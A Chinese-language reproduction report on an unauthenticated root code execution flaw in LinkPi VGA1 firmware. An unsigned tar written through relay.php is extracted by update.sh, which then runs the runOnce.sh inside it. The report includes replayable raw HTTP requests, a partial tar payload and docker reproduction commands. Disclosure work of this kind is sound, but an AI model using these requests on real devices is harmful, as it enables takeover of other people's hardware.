# VULN-update-unsigned-tar-runonce-rce —— LinkPi VGA1 20260930 未验签升级包 `update.sh` 解包执行（relay 写 `/link/update/payload.tar` → `tar -xof` + `runOnce.sh`，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi VGA1（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:77775c2195743913311279b8b7973c541536174d9eccbbc1b70bfa2b223ac6b2`）
- 组件：`/link/shell/update.sh` + `relay.php conf/saveConfigFile`（写 `/link/update/`）
- 根因：
  - `update.sh` 对 `/link/update/` 里的升级包不做签名/哈希校验，直接 `tar -xof ... -C /` 并执行包内 `link/shell/runOnce.sh`。
  - 未认证 `relay.php conf/saveConfigFile` 能把任意 tar 写到 `/link/update/payload.tar`（该目录 0777），无需上传接口。
- 触发：未认证 `POST /link/relay.php conf/saveConfigFile` 写 `/link/update/payload.tar`（USTAR 包，含 `link/shell/runOnce.sh` 0777，命令写 `id > /link/config/upd_<x>.txt` 并带 nonce）→ `update.sh` 被触发（真机：重启后 init.sh 第 5 行）。
- 可观察现象（实测）：
  - `relay.php` 写 tar 返回 `{"result":"OK"}`。
  - watcher 执行 update.sh 后 `GET /config/upd_9f782bea.txt` 返回 `uid=0(root)` 与 `nonce=RV-...`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-update-unsigned-tar-runonce-rce.pcap`（164 帧，sha256 `6e47084dcb8a104cee1641273d4d9129be834b7a95ec9bed13fc997064c1a5c1`）、`poc/VULN-update-unsigned-tar-runonce-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 真机时序：`init.sh` 第 5 行每次启动执行 `/link/shell/update.sh`（root）。因此真机路径：未认证写 `/link/update/<file>` → 设备重启 → 开机 update.sh `mv` 成 `update.tar` → `tar -xof ... -C /` → `runOnce.sh` 执行。未认证重启入口 `relay.php system/systemReboot` 可达（200 success），但容器无 CAP_SYS_BOOT，未实测重启。
- 前提：`/link/update` 为空（出厂状态；有残留文件时 `mv` 可能报错但不影响 `need_upt=true`，下游 `tar -xof /link/update/update.tar` 仍执行）。
- 本实验容器内：镜像只起 php-fpm/nginx，不走 vendor init.sh。用容器内 watcher（docker exec）等待 `/link/update` 非空后按 init.sh 第 5 行执行 `. /etc/profile; sh /link/shell/update.sh`。镜像未改。
- update.sh 的其它副作用（容器内已观察）：`cp -rd /link/config /tmp/history_config`、`tar -xof … -C /`、`rm /link/update/*`、可选 `healConf.php`；执行后 `/link/shell/runOnce.sh` 被 update.sh 自己 `rm`。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-vga1-20260930.zip`（234,660,420 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-vga1-20260930.zip`，
  Last-Modified Thu, 29 Oct 2026 08:32:54 GMT）
  - zip sha256：`e3914a821e56a468ccffafce7da6acae6bda90a7795881543c34b8511fe8b1e3`
  - zip 内：`rootfs.ext4`（462,552,336 字节，**Android sparse v1.0**，sha256 `6e629fff14a456eb4b2c97ef7440843eccfca9c484cf816ec444fd4b009d75f4`）、
    `record.ext4`（104,797,676 字节，**Android sparse v1.0**，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `kernel`（4,645,761 字节，sha256 `ba8ce8d95a5493140a17e140fc34bf342b9d081f869a99717c62ce944c58fb17`）、
    `u-boot.bin`（512,662 字节，sha256 `56b9398bc103b4537cbd4451622614f894e0682ff5ac847945bf483ee309296d`）、
    `config`（959 字节）、`logo.bin/jpg`、`lcd.bin`、`led.bin`、`oled_update.bin`、`update.bin/jpg`；
    `config` 的 bootargs 为 `root=/dev/mmcblk0p5 rootfstype=ext4`，`chip=ss524v100`，`gpio=gpio12_5`。
  - 稀疏转原始：`tools/sparse2raw.py unz/rootfs.ext4 unz/rootfs.raw`（block=4096，256000 块 → 1,048,576,000 字节，
    ext4，UUID 57f8f4bc-abf4-655f-bf67-946fc0f9f25b，sha256 `09453b18c7169bf3a4d70c8c2b642dac8bacc4c2ca03036faade69f9d5c8083f`）。
  - 解包：在 `debian:bookworm-slim` 容器内 `debugfs -R "rdump / /out/rootfs" /unz/rootfs.raw`（debugfs 1.47.0，
    root 身份写入，保留 ext4 权限位）；共 3411 个文件。
    注：`var/run/crond.reboot` 在 ext4 中为 mode 000（root 所有），宿主用户无法 stat/打包（docker build 报
    xattr permission denied），仅对这一份 extracted 副本 `chmod 400` 后构建；其余文件未改。
  - Web 文件核对：`/link/webflex`（499 个文件）、`/usr/nginx/conf`（24 个文件）与 ENC1 / C3531DV200 20260930
    逐字节一致；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/ctx/root.php` sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`。
  - 与 ENC1 / C3531DV200 的关系：`/link/webflex` 与 `/usr/nginx/conf` 逐字节一致；`/link/shell` 除 `cron.sh`、
    `init/chip.sh`（芯片初始化）外一致（C3531DV200 里的 3 个 `.swp` 在 VGA1 不存在）；`/link/bin` 24 个文件，
    含 `Monitor`（C3531DV200 无）与 `IT6630`，全部为 ARM32 重新编译；
    BusyBox 为 **v1.31.1**（2022-12-19 05:25:31 PST；ENC1/ENC1V2 为 1.20.2，ENC1V3 为 1.31.1，C3531DV200 为
    1.30.1，AHD01 为 1.34.1）；PHP 8.0.28、nginx 1.22.1 + nginx-http-flv-module 1.2.4 与 ENC1 一致。
- **镜像**：`linkpi-vga1:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:77775c2195743913311279b8b7973c541536174d9eccbbc1b70bfa2b223ac6b2`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样（ARM32 EABI5，glibc 2.29 armhf，`/lib/ld-linux-armhf.so.3`）；
    ARM32 厂商二进制在本 linux/arm64 容器经 binfmt/qemu 执行，厂商 php-fpm、nginx 及每条报告临时拉起的
    daemon 均显式用 `qemu-arm-static` 运行；`/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 厂商 `/etc/profile` 设 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`（rootfs 的 glibc 无 `ld.so.cache`，
    不设则 php-fpm 找不到 `libonig.so.5` 等）；entry.sh 同样 export。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`qemu-arm-static /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `qemu-arm-static /usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.31.1，
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200 且带 `<title>LinkPi</title>`；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 架构/工具链：ARM32 EABI5（glibc 2.29 armhf），ENC1 为 ARM32 uClibc；C3531DV200 为 aarch64 glibc 2.29。
  2. 机型配置：`group.json` `type`=VGA1；`hardware.json` `fac`/`model`=VGA1、`chip`=SS524V100、
     `function.remote`=true、`function.button`=false；`hardware.json` 的 `gpio` 段为 `type=sysfs`、`name=gpio12_5`、
     `mux`=`bspmm 0x10FF0114 0x1001`、`index`=101；`config.json` 35,433 字节。
  3. `/link/bin/Monitor` 存在（`/RPC6`→127.0.0.1:7020），只注册 `remote` 一个对象；JSON-RPC 空指针条目经 `/RPC6`。
  4. BusyBox v1.31.1（与 ENC1V3 相同）→ 影响 `uploadPatch.php` 的 tar 符号链接行为：VGA1 上 tar 拒绝创建
     符号链接（`can't create symlink`）。
  5. 本轮 22 条 VULN 核验结果（20 条从 ENC1 迁移 + 2 条新发现：`VULN-relay-devmode-nginxconf-rce`、`VULN-jsonrpc-null-deref-netmanager-dos`）见 `README.md` 表格。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 挂一个等待 `/link/update` 非空后执行 `update.sh` 的 watcher（等价于重启后 init.sh 第 5 行）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_vga1_20260930 linkpi-vga1:20260930
PORT=$(docker port linkpi_vga1_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_vga1_20260930 sh -c '. /etc/profile; i=0; while [ $i -lt 900 ]; do [ -n "$(ls -A /link/update 2>/dev/null)" ] && break; sleep 0.2; i=$((i+1)); done; . /etc/profile; sh /link/shell/update.sh > /tmp/update.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-update-unsigned-tar-runonce-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-update-unsigned-tar-runonce-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/upd_9f782bea.txt` | 404 | 153 |
| 42 | `POST /link/relay.php` | 200 |  |
| 57 | `GET /config/upd_9f782bea.txt` | 404 | 153 |
| 69 | `GET /config/upd_9f782bea.txt` | 404 | 153 |
| 81 | `GET /config/upd_9f782bea.txt` | 404 | 153 |
| 93 | `GET /config/upd_9f782bea.txt` | 404 | 153 |
| 105 | `GET /config/upd_9f782bea.txt` | 404 | 153 |
| 117 | `GET /config/upd_9f782bea.txt` | 404 | 153 |
| 129 | `GET /config/upd_9f782bea.txt` | 200 | 73 |
| 141 | `GET /config/upd_src_05cd67dc.txt` | 200 | 3300 |
| 157 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-bb6573198ddc1bb37809e1ee
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=4569c3de9112177528129c140cdf881c; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/upd_<hex>.txt` → 404

```http
GET /config/upd_9f782bea.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-bb6573198ddc1bb37809e1ee
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 写 `update/payload.tar`（无签名校验）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 60276
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-bb6573198ddc1bb37809e1ee
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "update/payload.tar", "data": "link/shell/runOnce.sh\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u00…（后续 60016 字节省略）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

注：body 共 60 276 字节：`data` 是把 USTAR tar（含 `link/shell/runOnce.sh`，mode 0777）按 JSON 字符串转义后的内容（`\u0000` 是 tar 的 NUL 填充）。完整构造见 `poc/VULN-update-unsigned-tar-runonce-rce.py` 的 `build_tar()`。

### 第 4 步：读回：`GET /config/upd_<hex>.txt` → `uid=0(root)` + `nonce=…`（init.sh 第 5 行 `update.sh` 解包 tar 并执行 `runOnce.sh`）

```http
GET /config/upd_9f782bea.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-bb6573198ddc1bb37809e1ee
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
nonce=RV-bb6573198ddc1bb37809e1ee
```

注：容器内 `update.sh` 由启动流程/watcher 触发（PoC 用 docker exec 等价模拟），无额外 HTTP 请求。

### 第 5 步：来源：`GET /config/upd_src_<hex>.txt`

```http
GET /config/upd_src_05cd67dc.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-bb6573198ddc1bb37809e1ee
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  11: 0B0011AC:0050 0141A8C0:E444 01 00000000:00000000 00:00000000 00000000     0        0 454339494 1 000000002c8d1710 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-update-unsigned-tar-runonce-rce.pcap`：**164 帧**；sha256 `6e47084dcb8a104cee1641273d4d9129be834b7a95ec9bed13fc997064c1a5c1`
- nonce：`RV-bb6573198ddc1bb37809e1ee`（MANIFEST 同名；PCAP 原始字节出现 **14** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57728`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/upd_9f782bea.txt -> 404 before trigger: HTTP 404` |
| PASS | `tar: built USTAR with link/shell/runOnce.sh (mode 0777), 10240 bytes, ASCII/JSON-safe: 10240 bytes` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile writes /link/update/payload.tar: HTTP 200 body[:80]='{\n    "result": "OK"\n}'` |
| PASS | `verify: GET /config/upd_9f782bea.txt -> uid=0(root) (update.sh tar extraction + runOnce.sh): HTTP 200 body='uid=0(root) gid=0(root) groups=0(root)\nnonce=RV-bb6573198ddc1bb37809e1ee'` |
| PASS | `nonce: probe output carries the run nonce: nonce=RV-bb6573198ddc1bb37809e1ee` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.11', 80, '192.168.65.1', 58436)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启路径（容器无法 reboot）。
- 末尾 `healConf.php` 分支。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-update-unsigned-tar-runonce-rce.md`
